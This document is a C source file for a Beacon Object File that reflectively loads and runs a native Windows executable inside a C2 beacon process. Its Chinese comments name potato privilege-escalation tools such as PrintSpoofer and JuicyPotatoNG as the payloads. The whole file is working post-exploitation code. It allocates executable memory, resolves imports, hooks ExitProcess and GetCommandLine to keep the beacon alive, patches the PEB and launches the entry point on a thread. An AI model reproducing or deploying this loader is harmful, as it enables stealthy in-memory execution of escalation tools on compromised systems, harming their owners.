// ============================================================================
// pe_run.c — 在内存里加载并运行一个**原生** PE（EXE）
// ============================================================================
// 用途： potato-kit 的"直接用上游二进制"路线 —— 上游的 PrintSpoofer.exe /
//       JuicyPotatoNG.exe / RoguePotato.exe 等都是原生 C++ 程序，不需要 CLR，
//       直接映射进信标进程就能跑（和 CS 里 execute-assembly 的思路一样）。
//
// 参数（由 axs 用 ax.bof_pack("bytes,wstr", [...]) 传入）：
//   bytes  pe      —— EXE 文件内容（axs 侧用 ax.encode_file("base64", path) 转 base64）
//   wstr   cmdline —— 给该 EXE 的命令行（改写 PEB 的 ProcessParameters->CommandLine）
//
// 编译（COFF）：
//   x86_64-w64-mingw32-gcc -c -Os -fno-builtin -fno-stack-protector \
//        -fno-asynchronous-unwind-tables -fno-unwind-tables -fno-ident \
//        -o pe_run.x64.o pe_run.c
//
// 限制：不支持 .NET(C#) 的 EXE（SweetPotato / GodPotato）—— 需要 CLR 宿主，另做。
// ============================================================================

#include <windows.h>

typedef struct {
    char* original;
    char* buffer;
    int   size;
    int   length;
} datap;

DECLSPEC_IMPORT void  BeaconDataParse(datap* parser, char* buffer, int size);
DECLSPEC_IMPORT char* BeaconDataExtract(datap* parser, int* size);
DECLSPEC_IMPORT void  BeaconPrintf(int type, const char* fmt, ...);

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR  0x0d

DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT HMODULE WINAPI KERNEL32$LoadLibraryA(LPCSTR);
DECLSPEC_IMPORT FARPROC WINAPI KERNEL32$GetProcAddress(HMODULE, LPCSTR);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$CreateThread(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT void    WINAPI KERNEL32$ExitThread(DWORD);
DECLSPEC_IMPORT LPWSTR  WINAPI KERNEL32$GetCommandLineW(void);
DECLSPEC_IMPORT LPSTR   WINAPI KERNEL32$GetCommandLineA(void);

// ---------------------------------------------------------------------------
static int eqstr(const char* a, const char* b)
{
    if (!a || !b) return 0;
    while (*a && *b) { if (*a != *b) return 0; a++; b++; }
    return *a == *b;
}

static void copybytes(void* dst, const void* src, unsigned n)
{
    unsigned char* d = (unsigned char*)dst;
    const unsigned char* s = (const unsigned char*)src;
    for (unsigned i = 0; i < n; i++) d[i] = s[i];
}

// EXE 的 CRT 用 GetCommandLineA/W 拿参数；Windows 把命令行缓存在内核基里，改写 PEB 的
// ProcessParameters->CommandLine 并不会让 GetCommandLine 返回新值（实测）。
// 所以直接在导入表里把这两个 API 换成我们的桩，返回我们准备好的字符串。
static char*   g_cmdA = NULL;
static wchar_t* g_cmdW = NULL;
static char* WINAPI GetCommandLineAStub(void) { return g_cmdA ? g_cmdA : ""; }
static wchar_t* WINAPI GetCommandLineWStub(void) { return g_cmdW ? g_cmdW : L""; }

// EXE 里 exit() 会调 ExitProcess —— 在信标进程里那会把整个 beacon 干掉。
// 把导入表里的 ExitProcess 指到本桩，改成 ExitThread：只结束我们开的那个线程。
static void ExitProcessStub(unsigned int code)
{
    (void)code;
    KERNEL32$ExitThread(0);
}

// ---------------------------------------------------------------------------
typedef struct { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } USTR;

void go(char* args, int len)
{
    datap parser;
    BeaconDataParse(&parser, args, len);

    int peLen = 0;
    char* pe = BeaconDataExtract(&parser, &peLen);
    int wlen = 0;
    char* wcmd = BeaconDataExtract(&parser, &wlen);   // UTF-16 命令行（可空）

    if (!pe || peLen < 0x40 || pe[0] != 'M' || pe[1] != 'Z') {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: not a PE image (len=%d)\n", peLen);
        return;
    }

    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)pe;
    if ((int)dos->e_lfanew <= 0 || (int)dos->e_lfanew + 0x100 > peLen) {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: bad e_lfanew\n");
        return;
    }
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(pe + dos->e_lfanew);
    if (nt->Signature != 0x00004550) {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: bad PE signature\n");
        return;
    }

    DWORD magic = nt->OptionalHeader.Magic;
    DWORD imageSize = nt->OptionalHeader.SizeOfImage;
    DWORD headersSize = nt->OptionalHeader.SizeOfHeaders;
    ULONGLONG prefBase = (ULONGLONG)nt->OptionalHeader.ImageBase;
    DWORD entryRva = nt->OptionalHeader.AddressOfEntryPoint;

#ifdef _WIN64
    if (magic != 0x20b) { BeaconPrintf(CALLBACK_ERROR, "pe_run: not PE32+ (magic=0x%lx)\n", magic); return; }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) { BeaconPrintf(CALLBACK_ERROR, "pe_run: machine=0x%x (need x64)\n", nt->FileHeader.Machine); return; }
#else
    if (magic != 0x10b) { BeaconPrintf(CALLBACK_ERROR, "pe_run: not PE32 (magic=0x%lx)\n", magic); return; }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_I386) { BeaconPrintf(CALLBACK_ERROR, "pe_run: machine=0x%x (need x86)\n", nt->FileHeader.Machine); return; }
#endif

    // 先尝试按 PreferredBase 分配（省掉重定位），失败再换任意地址
    BYTE* base = (BYTE*)KERNEL32$VirtualAlloc((LPVOID)prefBase, imageSize,
                                              MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!base)
        base = (BYTE*)KERNEL32$VirtualAlloc(NULL, imageSize,
                                           MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!base) {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: VirtualAlloc(%lu) failed (%lu)\n", imageSize, KERNEL32$GetLastError());
        return;
    }

    // 1) 头 + 各段
    copybytes(base, pe, headersSize);
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (sec->SizeOfRawData == 0 || sec->PointerToRawData == 0) continue;
        DWORD raw = sec->SizeOfRawData;
        if ((int)sec->PointerToRawData + (int)raw > peLen) raw = (DWORD)(peLen - sec->PointerToRawData);
        copybytes(base + sec->VirtualAddress, pe + sec->PointerToRawData, raw);
    }

    // 2) 重定位（delta != 0 时）
    ULONGLONG delta = (ULONGLONG)base - prefBase;
    IMAGE_DATA_DIRECTORY* dir = nt->OptionalHeader.DataDirectory;
    if (delta != 0 && dir[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress &&
        dir[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size) {
        BYTE* rel = base + dir[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
        DWORD left = dir[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;
        while (left > 8) {
            DWORD pageRva = *(DWORD*)rel;
            DWORD blockSize = *(DWORD*)(rel + 4);
            if (blockSize < 8 || blockSize > left) break;
            WORD* ent = (WORD*)(rel + 8);
            DWORD cnt = (blockSize - 8) / 2;
            for (DWORD j = 0; j < cnt; j++) {
                DWORD type = ent[j] >> 12;
                DWORD off = ent[j] & 0x0FFF;
                BYTE* target = base + pageRva + off;
                if (type == IMAGE_REL_BASED_DIR64)
                    *(ULONGLONG*)target += delta;
                else if (type == IMAGE_REL_BASED_HIGHLOW)
                    *(DWORD*)target += (DWORD)delta;
#ifdef _WIN64
                else if (type == IMAGE_REL_BASED_HIGH)
                    *(WORD*)target += (WORD)((delta >> 16) & 0xFFFF);
#endif
            }
            left -= blockSize;
            rel += blockSize;
        }
    }

    // 3) 导入表：解析并修正 IAT（ExitProcess 打桩）
    int fixed = 0, failed = 0;
    DWORD impRva = dir[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
    if (impRva) {
        IMAGE_IMPORT_DESCRIPTOR* imp = (IMAGE_IMPORT_DESCRIPTOR*)(base + impRva);
        while (imp->Name) {
            const char* dllname = (const char*)(base + imp->Name);
            HMODULE h = KERNEL32$LoadLibraryA(dllname);
            if (!h) { failed++; imp++; continue; }
            ULONG_PTR* thunk = (ULONG_PTR*)(base + (imp->FirstThunk ? imp->FirstThunk : imp->OriginalFirstThunk));
            ULONG_PTR* names = imp->OriginalFirstThunk ? (ULONG_PTR*)(base + imp->OriginalFirstThunk) : thunk;
            for (unsigned i = 0; names[i]; i++) {
                if (names[i] & (ULONG_PTR)~(ULONG_PTR)0x7FFFFFFF) {
                    // 按序号导入
                    thunk[i] = (ULONG_PTR)KERNEL32$GetProcAddress(h, (LPCSTR)(names[i] & 0xFFFF));
                } else {
                    const char* fname = (const char*)(base + (names[i] & 0x7FFFFFFF) + 2);
                    if (eqstr(fname, "GetCommandLineA") && wcmd)
                        thunk[i] = (ULONG_PTR)GetCommandLineAStub;
                    else if (eqstr(fname, "GetCommandLineW") && wcmd)
                        thunk[i] = (ULONG_PTR)GetCommandLineWStub;
                    else if (eqstr(fname, "ExitProcess"))
                        thunk[i] = (ULONG_PTR)ExitProcessStub;
                    else
                        thunk[i] = (ULONG_PTR)KERNEL32$GetProcAddress(h, fname);
                }
                if (thunk[i]) fixed++; else failed++;
            }
            imp++;
        }
    }

    // 4) TLS 回调（若有）
    DWORD tlsRva = dir[IMAGE_DIRECTORY_ENTRY_TLS].VirtualAddress;
    if (tlsRva) {
        IMAGE_TLS_DIRECTORY* tls = (IMAGE_TLS_DIRECTORY*)(base + tlsRva);
        if (tls->AddressOfCallBacks) {
            ULONGLONG* cb = (ULONGLONG*)tls->AddressOfCallBacks;
            for (int i = 0; cb[i] && i < 8; i++) {
                typedef void (WINAPI *pfnTls)(PVOID, DWORD, PVOID);
                ((pfnTls)cb[i])((PVOID)base, DLL_PROCESS_ATTACH, NULL);
            }
        }
    }

    // 5) 准备命令行缓冲（GetCommandLineA/W 的桩会返回它们）；PEB 的改写只是附带的
    if (wcmd && wlen > 2) {
        g_cmdW = (wchar_t*)KERNEL32$VirtualAlloc(NULL, wlen + 16, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        g_cmdA = (char*)KERNEL32$VirtualAlloc(NULL, wlen + 16, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (g_cmdW) {
            wchar_t* src = (wchar_t*)wcmd;
            int i = 0;
            for (; i < (int)(wlen / 2) && src[i]; i++) {
                g_cmdW[i] = src[i];
                if (g_cmdA) g_cmdA[i] = (src[i] < 128) ? (char)src[i] : '?';
            }
            g_cmdW[i] = 0;
            if (g_cmdA) g_cmdA[i] = 0;
        }

#ifdef _WIN64
        BYTE* peb = (BYTE*)__readgsqword(0x60);
#else
        BYTE* peb = (BYTE*)__readfsdword(0x30);
#endif
        BYTE* pp = *(BYTE**)(peb + 0x20);            // PEB->ProcessParameters
        USTR* cl = (USTR*)(pp + (sizeof(void*) == 8 ? 0x70 : 0x40));
        cl->Buffer = (PWSTR)wcmd;
        cl->Length = (USHORT)(wlen - 2);
        cl->MaximumLength = (USHORT)wlen;
        *(BYTE**)(peb + (sizeof(void*) == 8 ? 0x10 : 0x08)) = base;   // PEB->ImageBaseAddress
        /* 实测：GetCommandLineW 返回进程启动时缓存的缓冲，改 PEB 的指针/长度无效。
           所以把它指向的那块内存**原地覆盖**成我们的命令行（放得下才覆盖，否则截断）。 */
        /* 同样处理 ANSI 版缓存（msvcrt 的 __getmainargs 走它） */
        { LPSTR cura = KERNEL32$GetCommandLineA();
          if (cura && g_cmdA) {
              int capa = 0; while (cura[capa]) capa++;
              int na = 0; while (g_cmdA[na]) na++;
              int ma = (na < capa) ? na : capa;
              for (int k = 0; k < ma; k++) cura[k] = g_cmdA[k];
              cura[ma] = 0;
          } }
        { LPWSTR cur = KERNEL32$GetCommandLineW();
          if (cur && g_cmdW) {
              int cap = 0; while (cur[cap]) cap++;
              int n = 0; while (g_cmdW[n]) n++;
              int m = (n < cap) ? n : cap;
              for (int k = 0; k < m; k++) cur[k] = g_cmdW[k];
              cur[m] = 0;
          } }

        BeaconPrintf(CALLBACK_OUTPUT, "pe_run: cmdline patched (%d bytes)\n", wlen);
    }

    // 6) 起线程跑入口点
    if (!entryRva) {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: no entry point (DLL? not supported)\n");
        return;
    }
    DWORD tid = 0;
    HANDLE hThr = KERNEL32$CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)(base + entryRva),
                                        NULL, 0, &tid);
    if (!hThr) {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: CreateThread failed (%lu)\n", KERNEL32$GetLastError());
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "pe_run: ok base=%p size=%lu entry=%p tid=%lu imports_ok=%d imports_bad=%d reloc=%d\n",
                 base, imageSize, base + entryRva, tid, fixed, failed, delta != 0);
}

